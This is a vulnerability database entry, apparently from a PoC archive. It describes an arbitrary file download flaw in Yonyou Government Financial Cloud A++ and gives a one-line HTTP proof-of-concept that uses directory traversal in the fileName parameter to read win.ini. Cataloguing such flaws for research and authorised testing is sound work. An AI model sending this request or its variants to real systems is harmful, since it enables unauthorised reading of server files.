---
title: 用友政务财务云A++ ma/emp/maEmp/download 任意文件下载漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 用友
product: 用友政务财务云A++
published: '2024-05-09'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/5b4c6f47-2481-4e2f-a206-7982c9b447cc
biupoc_url: https://poc.biu.life/ti/zyE6CkeANpH6Fw6pCSxnx-pEhsww4_KSH0QJkyCTC7UA4plGAXkFLLopy28sPW1tHMwf9J6mOIUT0ugRUDoSmgpEYMUgchueUl19StE8oHs_5JbsiB4JwZ-3JH0NYmJo
references: []
---

# 用友政务财务云A++ ma/emp/maEmp/download 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zyE6CkeANpH6Fw6pCSxnx-pEhsww4_KSH0QJkyCTC7UA4plGAXkFLLopy28sPW1tHMwf9J6mOIUT0ugRUDoSmgpEYMUgchueUl19StE8oHs_5JbsiB4JwZ-3JH0NYmJo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：用友政务财务云A++
- **收录日期**：2024-05-09
- **PoC 状态**：Public

## 描述

用友政务财务云A++ ma/emp/maEmp/download 任意文件下载漏洞

## PoC

```http
GET /ma/emp/maEmp/download?fileName=../../../../../../../../../C://Windows//win.ini HTTP/1.1
```

独立文件：[`pocs/2024/2024_用友政务财务云a-ma-emp-maemp-download-任意文件下载漏洞.http`](../../pocs/2024/2024_用友政务财务云a-ma-emp-maemp-download-任意文件下载漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/5b4c6f47-2481-4e2f-a206-7982c9b447cc
- 无
